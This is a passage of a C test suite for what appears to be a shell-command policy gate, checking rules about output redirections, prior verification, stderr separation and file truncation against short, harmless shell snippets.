  const sg_effect_clause_t invalidator = {.kind =
                                              SG_EFFECT_COMMAND_FILE_OPERAND,
                                          .owner_policy = change,
                                          .operand_model = &writer};
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {.id = 4832,
                           .outcome = SG_VERDICT_DENY,
                           .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                                     .path = "/project/a",
                                     .path_length = sizeof("/project/a") - 1u},
                           .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                      .owner_policy = verify,
                                      .operand_model = &verifier},
                           .join = SG_EFFECT_JOIN_FILE,
                           .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
                           .invalidator = &invalidator};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >b", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && : >b >a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path b && : >b >a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4832);

  check_with_limits(gate, "verify_path /project/a && : >./a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path nested/../a && : >/project/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4832);

  check_with_limits(
      gate, "if probe; then verify_path a; else verify_path ./a; fi && : >a",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "if probe; then verify_path a; else true; fi && : >a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4832);

  check_with_limits(gate, "! verify_path a || : >a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "! verify_path a && : >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);

  check_with_limits(gate, "verify_path a >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);
  check_with_limits(gate, "verify_path a && { probe; } >a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ verify_path a; } >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);

  st_policy_t *emit = command_policy("emit receipt");
  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  nonappend.first.owner_policy = emit;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, "emit receipt >>a; emit scratch >a; emit receipt >b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit receipt &>a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(emit);

  check_with_limits(gate, "verify_path a && { change_path ./a; : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4832);
  check_with_limits(gate,
                    "verify_path a && { change_path /elsewhere/a; : >a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  check_with_limits(gate, "verify_path a && { change_path \"$target\"; : >a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4832);
  check_with_limits(gate, "change_path \"$target\"; verify_path a && : >a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char retained[] = "verify_path a && : >a";
  CHECK(shell_dep_graph_parse(retained, sizeof retained - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 4832 &&
        missing.first_edge == UINT32_MAX);
  check_with_limits(gate, "verify_path a && : >a &", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);

  sg_effect_rule_t budget = rule;
  budget.id = 4833;
  budget.second = (sg_effect_clause_t){0};
  budget.join = 0;
  budget.invalidator = NULL;
  budget.action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  budget.max_attempts = 1;
  sg_effect_rule_t combined[] = {budget, rule};
  combined[0].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check_with_limits(gate, "verify_path a && : &>a", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, ": &>a", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    4832);
  check_with_limits(gate, "verify_path a && : >a >./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY_ESCALATE, 4833);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t reverse[] = {rule, rule};
  reverse[0].outcome = SG_VERDICT_DENY_ESCALATE;
  reverse[1].id = 4834;
  reverse[1].second = (sg_effect_clause_t){0};
  reverse[1].join = 0;
  reverse[1].invalidator = NULL;
  reverse[1].action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  reverse[1].max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, reverse, 2) == SG_OK);
  check_with_limits(gate, "verify_path a && : >a >b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && : >a >./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4834);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t switch_scope[] = {rule, rule, rule};
  switch_scope[0].id = 4835;
  switch_scope[0].outcome = SG_VERDICT_DENY_ESCALATE;
  switch_scope[1].id = 4836;
  switch_scope[1].first.path = "/project";
  switch_scope[1].first.path_length = sizeof("/project") - 1u;
  switch_scope[1].first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  switch_scope[2].id = 4837;
  switch_scope[2].first.path = "/project";
  switch_scope[2].first.path_length = sizeof("/project") - 1u;
  switch_scope[2].first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, switch_scope, 3) == SG_OK);
  check_with_limits(gate, "verify_path a && : >a >b", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4837);
  check_with_limits(gate, "verify_path a && : >a >/elsewhere/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4836);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t bounded = rule;
  bounded.id = 4838;
  bounded.second = (sg_effect_clause_t){0};
  bounded.join = 0;
  bounded.invalidator = NULL;
  bounded.action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  bounded.max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, &bounded, 1) == SG_OK);
  const char source[] = ": &>a >./a 1>&-";
  sg_effect_result_t crossing = check_with_limits(
      gate, source, &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4838);
  const shell_dep_doc_t *second =
      &graph.nodes[graph.edges[crossing.first_edge].to].doc;
  CHECK(second->path_len == 3u && !memcmp(second->path, "./a", 3u));
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t options[] = {rule, rule};
  options[1].id = 4839;
  options[1].second = (sg_effect_clause_t){0};
  options[1].join = 0;
  options[1].invalidator = NULL;
  options[1].action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  options[1].max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, options, 2) == SG_OK);
  check_with_limits(gate,
                    "verify_path a && if probe; then : >a; else : &>./a; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "verify_path a && { : >a; if probe; then : >./a; fi; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4839);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t paired[] = {rule, rule};
  paired[1].id = 4840;
  paired[1].action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  paired[1].invalidator = NULL;
  paired[1].second = invalidator;
  paired[1].second.path = rule.first.path;
  paired[1].second.path_length = rule.first.path_length;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check_with_limits(gate, "verify_path a && { : >a; change_path a; }", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path a && : >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4840);
  check_with_limits(gate, ": >a; change_path a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t invalid = rule;
  invalid.first.path = "a";
  invalid.first.path_length = 1;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.path = rule.first.path;
  invalid.second.path_length = rule.first.path_length;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "verify_path b && : >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4832);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].outcome = SG_VERDICT_REVIEW;
  }
  large[RULES - 1u].outcome = SG_VERDICT_DENY;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, "verify_path a && : >a >b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify_path b && : >a >b", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(change);
  st_policy_free(verify);
  st_policy_free(commands);
}

static void test_declared_diagnostic_separation(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("emit_json");
  add_command_pattern(commands, "receive");
  add_command_pattern(commands, "other");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *producer = command_policy("emit_json");
  add_command_pattern(producer, "echo *");
  add_command_pattern(producer, "printf * *");
  sg_effect_rule_t rule = {.id = 4845,
                           .outcome = SG_VERDICT_DENY,
                           .action = SG_EFFECT_REQUIRE,
                           .first = {.kind = SG_EFFECT_COMMAND_OUTPUTS_SEPARATE,
                                     .owner_policy = producer}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_relation = true;
  check_with_limits(gate, "( printf '%s' row >data 2>diag )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( printf '%s' row >data 2>&1 )", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( echo row >data 2>diag )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( echo row >data 2>&1 )", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json >data 2>diag )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( emit_json ) >data 2>diag", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( emit_json >data 2>&1 >next )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( emit_json ) >data 2>&1 >next", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( { emit_json; } ) >data 2>diag", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( emit_json 2>diag | [[ -n yes ]] )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( emit_json | [[ -n yes ]] )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( printf '%s' row | [[ -n yes ]] )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( echo row |& [[ -n yes ]] )", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( exit 0; emit_json >data 2>diag )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  const char *split[] = {"emit_json >data 2>diag",
                         "emit_json >data 2>&1 >next",
                         "emit_json 2>diag | receive",
                         "emit_json 2>&-",
                         "{ emit_json; } >data 2>diag",
                         "false && emit_json",
                         "other >data 2>&1"};
  for (size_t j = 0; j < sizeof split / sizeof *split; ++j)
    check_with_limits(gate, split[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( emit_json >data 2>&1 )", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json ) &>data", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json ) >data 2>./data", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( ( emit_json ) ) &>data", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json 2>diag |& [[ -n yes ]] )", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4845);
  const char *shared[] = {"emit_json >data 2>&1", "emit_json >data 2>./data",
                          "emit_json 2>&1 | receive",
                          "emit_json 2>diag |& receive",
                          "{ emit_json; } &>data"};
  for (size_t j = 0; j < sizeof shared / sizeof *shared; ++j) {
    sg_effect_result_t hit = check_with_limits(
        gate, shared[j], &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4845);
    CHECK(hit.first_owner < graph.node_count && hit.first_edge == UINT32_MAX);
    CHECK(graph.nodes[hit.first_owner].cmd.launch_output_relation ==
          SHELL_DEP_LAUNCH_OUTPUT_SHARED);
  }
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4845);
  /* An uncaptured launch in an unsupported graph is not proof of
   * unreachable setup. Keep the missing evidence distinct from the
   * modeled short-circuit above. */
  check_with_limits(gate, "false && emit_json 2>&1", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "emit_json", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "emit_json 2>/dev/stdout | receive", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json )", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json 2>/dev/stdout | [[ -n yes ]] )", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json >\"$file\" 2>diag )", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json ) | receive", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json >data 2>diag ) &", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( emit_json >data 2>diag | receive )", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4845);
  check_with_limits(gate, "( other ) >data 2>diag; emit_json", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4845);
  const char nocapture[] = "emit_json 2>diag | receive";
  CHECK(shell_dep_graph_parse(nocapture, sizeof nocapture - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  sg_effect_result_t omitted;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &omitted) ==
        SG_OK);
  CHECK(omitted.status == SG_EFFECT_UNKNOWN && omitted.rule_id == 4845);
  check_with_limits(gate, nocapture, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "emit_json 2>&1", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4845);
  sg_gate_free(gate);
  st_policy_free(producer);
  st_policy_free(commands);
}

static void test_declared_input_truncation(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_path *");
  add_command_pattern(commands, "emit_path");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *reader = command_policy("inspect_path *");
  const sg_effect_operand_model_t input = {.shape_policy = reader,
                                           .command =
                                               OPERAND_TEXT("inspect_path"),
                                           .argument = 1};
  sg_effect_rule_t rule = {
      .id = 4844,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN_TRUNCATE},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = reader,
                 .operand_model = &input},
      .join = SG_EFFECT_JOIN_OWNER | SG_EFFECT_JOIN_FILE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  const char *matches[] = {"inspect_path f >./f", "inspect_path /project/f &>f",
                           "inspect_path f >|f 1>&-",
                           "inspect_path f >f >receipt",
                           "inspect_path f >f <input"};
  for (size_t j = 0; j < sizeof matches / sizeof *matches; ++j) {
    sg_effect_result_t hit = check_with_limits(
        gate, matches[j], &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4844);
    CHECK(hit.first_owner == hit.second_owner);
    CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
    CHECK(graph.nodes[graph.edges[hit.first_edge].to].doc.path_open_mode ==
          SHELL_DEP_PATH_OPEN_TRUNCATE);
  }
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4844);
  const char *nonmatches[] = {
      "inspect_path f >>f",           "inspect_path f &>>f",
      "inspect_path f <>f",           "inspect_path f <f",
      "inspect_path f >other",        "false && inspect_path f >f",
      "inspect_path f; emit_path >f", "emit_path >f; inspect_path f",
      "inspect_path f >dir/../f",     "inspect_path f >g 2>&1"};
  for (size_t j = 0; j < sizeof nonmatches / sizeof *nonmatches; ++j)
    check_with_limits(gate, nonmatches[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char no_capture[] = "inspect_path f >f 1>&-";
  CHECK(shell_dep_graph_parse(no_capture, sizeof no_capture - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t retained;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_NO_MATCH);

  sg_effect_rule_t possible = rule;
  possible.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &possible, 1) == SG_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN &&
        retained.verdict == SG_VERDICT_REVIEW &&
        retained.first_edge == UINT32_MAX);
  check_with_limits(gate, "inspect_path \"$file\" >f", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 4844);
  check_with_limits(gate, "inspect_path f >\"$file\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 4844);
  check_with_limits(gate, "inspect_path \"$file\" <>f", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t scoped = rule;
  scoped.first.path = "/project/tmp";
  scoped.first.path_length = sizeof("/project/tmp") - 1u;
  scoped.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &scoped, 1) == SG_OK);
  check_with_limits(gate, "inspect_path tmp/f >tmp/./f", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4844);
  check_with_limits(gate, "inspect_path tmp2/f >tmp2/f", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rule;
  invalid.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = (sg_effect_clause_t){0};
  invalid.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_OK);
  check_with_limits(gate, ": <>f", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >f", &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY,
                    4844);
  sg_gate_free(gate);
  st_policy_free(reader);
  st_policy_free(commands);
}

static void test_output_open_prior_success(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify a");
  add_command_pattern(commands, "verify b");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "cd *");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verify = command_policy("verify a");
  add_command_pattern(verify, "verify b");
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4820,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                .path = "/project/tree",
                .path_length = sizeof("/project/tree") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char *guarded[] = {"verify a && emit x >tree/out", "emit x >trees/out",
                           "emit x <tree/out", "probe"};
  for (size_t j = 0; j < sizeof guarded / sizeof *guarded; ++j)
    check_with_limits(gate, guarded[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "verify a; emit x >tree/out", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4820);
  check_with_limits(gate, "verify a >tree/verification-log", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);

  const char *short_covered[] = {"verify a && probe && emit x >tree/out",
                                 "verify a || verify b && >tree/out"};
  for (size_t j = 0; j < sizeof short_covered / sizeof *short_covered; ++j)
    check_with_limits(gate, short_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *short_unproved[] = {"verify a || >tree/out",
                                  "probe || verify a && emit x >tree/out"};
  for (size_t j = 0; j < sizeof short_unproved / sizeof *short_unproved; ++j)
    check_with_limits(gate, short_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *invert_covered[] = {"! verify a || emit x >tree/out",
                                  "! ! verify a && >tree/out"};
  for (size_t j = 0; j < sizeof invert_covered / sizeof *invert_covered; ++j)
    check_with_limits(gate, invert_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *invert_unproved[] = {"! verify a && emit x >tree/out",
                                   "! verify a; >tree/out"};
  for (size_t j = 0; j < sizeof invert_unproved / sizeof *invert_unproved; ++j)
    check_with_limits(gate, invert_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *compound_covered[] = {"verify a && { probe; } >tree/out",
                                    "{ verify a && emit x >tree/out; }"};
  for (size_t j = 0; j < sizeof compound_covered / sizeof *compound_covered;
       ++j)
    check_with_limits(gate, compound_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *compound_unproved[] = {"{ verify a; } >tree/out",
                                     "if verify a; then :; fi >tree/out"};
  for (size_t j = 0; j < sizeof compound_unproved / sizeof *compound_unproved;
       ++j)
    check_with_limits(gate, compound_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *branch_covered[] = {
      "if probe; then verify a; else verify b; fi && >tree/out",
      "if verify a; then >tree/out; fi"};
  for (size_t j = 0; j < sizeof branch_covered / sizeof *branch_covered; ++j)
    check_with_limits(gate, branch_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *branch_unproved[] = {
      "if probe; then verify a; else :; fi && >tree/out",
      "if verify a; then :; else >tree/out; fi"};
  for (size_t j = 0; j < sizeof branch_unproved / sizeof *branch_unproved; ++j)
    check_with_limits(gate, branch_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *prune_covered[] = {"false && emit x >tree/out",
                                 "exit 0; emit x >tree/out",
                                 "true || { :; } >tree/out"};
  for (size_t j = 0; j < sizeof prune_covered / sizeof *prune_covered; ++j)
    check_with_limits(gate, prune_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *prune_unproved[] = {">tree/out", "{ :; } >tree/out"};
  for (size_t j = 0; j < sizeof prune_unproved / sizeof *prune_unproved; ++j)
    check_with_limits(gate, prune_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *journal_covered[] = {"verify a && emit x >tree/out >elsewhere",
                                   "verify a && : >tree/out 1>&-"};
  for (size_t j = 0; j < sizeof journal_covered / sizeof *journal_covered; ++j)
    check_with_limits(gate, journal_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *journal_unproved[] = {"emit x >tree/out >elsewhere",
                                    ": >tree/out 1>&-",
                                    "emit x >tree/out 2>&1"};
  for (size_t j = 0; j < sizeof journal_unproved / sizeof *journal_unproved;
       ++j)
    check_with_limits(gate, journal_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *ordering_covered[] = {"verify a && emit x >tree/out; verify b"};
  for (size_t j = 0; j < sizeof ordering_covered / sizeof *ordering_covered;
       ++j)
    check_with_limits(gate, ordering_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *ordering_unproved[] = {
      ">tree/out; verify a", "verify a && >tree/first; emit x >tree/second"};
  for (size_t j = 0; j < sizeof ordering_unproved / sizeof *ordering_unproved;
       ++j)
    check_with_limits(gate, ordering_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4820);

  const char *failed_setup_covered[] = {
      "verify a <input && emit x >tree/out",
      "verify a >elsewhere && emit x >tree/out"};
  for (size_t j = 0;
       j < sizeof failed_setup_covered / sizeof *failed_setup_covered; ++j)
    check_with_limits(gate, failed_setup_covered[j], &limits,
                      SG_EFFECT_NO_MATCH, 0, 0);

  const char *failed_setup_unproved[] = {
      "verify a <input; >tree/out", "verify a >elsewhere || emit x >tree/out"};
  for (size_t j = 0;
       j < sizeof failed_setup_unproved / sizeof *failed_setup_unproved; ++j)
    check_with_limits(gate, failed_setup_unproved[j], &limits,
                      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);

  check_with_limits(gate, "verify a && emit x >tree/sub/../out", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  const char *dynamic_unproved[] = {"emit x >\"$target\"",
                                    "verify a && emit x >\"$target\"",
                                    "emit x >tree/sub/../out"};
  for (size_t j = 0; j < sizeof dynamic_unproved / sizeof *dynamic_unproved;
       ++j)
    check_with_limits(gate, dynamic_unproved[j], &limits, SG_EFFECT_UNKNOWN,
